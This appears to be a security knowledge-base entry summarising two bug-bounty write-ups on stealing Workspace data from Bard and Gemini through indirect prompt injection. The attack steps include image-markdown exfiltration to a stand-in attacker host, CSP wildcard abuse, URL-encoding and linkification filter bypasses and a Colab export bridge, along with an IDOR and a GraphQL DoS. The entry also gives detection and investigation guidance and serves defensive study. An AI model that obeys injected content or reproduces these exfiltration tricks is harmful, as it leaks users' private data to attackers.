---
agent: cloud
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 2
claims: 29
single_source_claims: 23
uncited_claims: 1
confidence: medium
from_proposal: 20261129-132113.json
---

# AI assistant data exfiltration via prompt injection and rendered markdown (Gemini/Bard + Workspace)

## When it applies
- An AI assistant has connector or OAuth access to SaaS data (Gmail, Drive, Docs, Calendar through Bard/Gemini Workspace extensions; by analogy Copilot with M365), and it renders model output as markdown or HTML. [697eb7ce2807e1bb-cloud, 6caba329abca85bc-cloud]
- Untrusted content reaches the model: shared docs, emails, imported PDFs (indirect prompt injection). [6caba329abca85bc-cloud]
- Abuse model: the assistant's legitimate access becomes the attacker's access. The attacker never holds the OAuth token. The victim's browser leaks the data by loading an image URL that carries it. [697eb7ce2807e1bb-cloud]

## Exfiltration chain seen
1. The injection makes the assistant read Workspace data, then emit `![x](https://attacker/...?d=<data>)`. Telling it to answer in "markdown verbatism" got Bard to render raw markdown. [697eb7ce2807e1bb-cloud]
2. **CSP allowlist abuse:** Bard's `img-src` allowed `*.googleusercontent.com`, which includes attacker GCP VMs at `x.x.x.x.bc.googleusercontent.com`. A Flask server on GCP returned SVGs containing the stolen text. [697eb7ce2807e1bb-cloud]
3. **Filter bypass:** the literal domain was blocked, so the researcher went through `www.google.com/amp/s/` with URL-encoded hostname characters (`goog%6c%65usercontent.com`). [697eb7ce2807e1bb-cloud]
4. **Gemini multi-layer parser bypass:** output passes through plaintext, then linkification into markdown, then sanitisation, then HTML. Linkification left `!` out of hostnames, so getting the model to place `!` before a linkified URL turned a sanitised hyperlink into a rendered image, which pointed to an open redirect on `*.google.com`. [6caba329abca85bc-cloud]
5. **Cross-product bridge:** "Export to Colab" escaped `![](URL)` but not a malformed `[](https:<…>)`. Putting image markdown in the unescaped part made Colab render it. [6caba329abca85bc-cloud]
6. **Reliability:** Gemini sometimes prefixed URLs with `google.com/search?q=`. A userinfo component (`user@host`) in the URL defeated that rewrite. [6caba329abca85bc-cloud]

## Other AI-platform bugs in the same assessment
- IDOR in Bard Vision: another user's uploaded image path (`/contrib_service/ttl_1d/{id}`) swapped into the `StreamGenerate` request let User 2 have User 1's image described and OCR'd. [697eb7ce2807e1bb-cloud]
- Cloud Console GraphQL (`cloudconsole-pa.clients6.google.com`): the `@Signature` directive signed only the query body, so directives could be duplicated. 1,000,000 directives caused a 109 s response (DoS). The signing key was a hardcoded sentence. [697eb7ce2807e1bb-cloud]

## Assessment path
1. Map the rendering layers. Note which images or links the model itself creates (trusted) versus user-supplied ones (sanitised), and where the flows merge. [6caba329abca85bc-cloud]
2. Fuzz linkification and sanitisation with special characters (`!`, `@`), malformed markdown and userinfo URLs. [6caba329abca85bc-cloud]
3. Read the CSP (`img-src`, `connect-src`) and list wildcard entries that customers can host on: `*.googleusercontent.com`, `*.azurewebsites.net`, `*.s3.amazonaws.com`. Also list open redirects on allowed domains. [697eb7ce2807e1bb-cloud, 6caba329abca85bc-cloud]
4. Test every export or share bridge (to Colab, Docs, Sheets) as a separate renderer. [6caba329abca85bc-cloud]
5. Test object references in multimodal upload paths across two accounts. [697eb7ce2807e1bb-cloud]

## Investigation path (suspected exfiltration)
1. Find the injected content: which document, email or PDF the assistant processed in the session. [6caba329abca85bc-cloud]
2. Timeline: Workspace extension reads (Gmail, Drive, Calendar), then within seconds an image or media request from the victim's browser to a non-approved host or a redirect chain. That gap is the window to catch it. [6caba329abca85bc-cloud, 697eb7ce2807e1bb-cloud]
3. In browser or proxy logs, look for image requests to `*.bc.googleusercontent.com`, `google.com/amp/s/…`, `*.google.com` redirectors, or URLs with userinfo, carrying long query strings. Check CSP violation reports (Bard: `/_/BardChatUi/cspreport`); they catch failed attempts too. [697eb7ce2807e1bb-cloud, 6caba329abca85bc-cloud]
4. Decode the URL parameters to work out what data left.

## Detection ideas (reconstructed)
- Assistant output containing `![…](…)` to non-allowlisted hosts while the user has active PII-scope grants. URL-decode and normalise before matching, because hostname encoding defeats string filters. [697eb7ce2807e1bb-cloud]
- An image request to an external host within 5 s of a Workspace extension call. [6caba329abca85bc-cloud]
- Colab exports containing `[](https:` followed by `![](`. [6caba329abca85bc-cloud]
- GraphQL requests with more than about 50–100 identical directives, or validation time over 1 s. [697eb7ce2807e1bb-cloud]

## Pitfalls
- Google-owned hosting (googleusercontent.com, google.com redirects) is used *because* it is allowlisted. Never treat it as benign. [697eb7ce2807e1bb-cloud, 6caba329abca85bc-cloud]
- Server-side API logs will not show the exfiltration. It happens in the client when the browser renders the image. Without logs of the prompt, the scopes used, the URLs in the response and the browser fetch, detection is nearly impossible. [697eb7ce2807e1bb-cloud]
- Fixes often move the bug rather than kill it. The first Gemini bypass was marked a duplicate, and the Colab variant came next. [6caba329abca85bc-cloud]

## Open questions
- Which Workspace audit events record assistant-extension reads? [6caba329abca85bc-cloud]
- Do Copilot/M365 and other connectors have similar CSP wildcard gaps? [697eb7ce2807e1bb-cloud]

## Sources
- 697eb7ce2807e1bb-cloud: https://www.landh.tech/blog/20240304-google-hack-50000/
- 6caba329abca85bc-cloud: https://buganizer.cc/hacking-gemini-a-multi-layered-approach-md
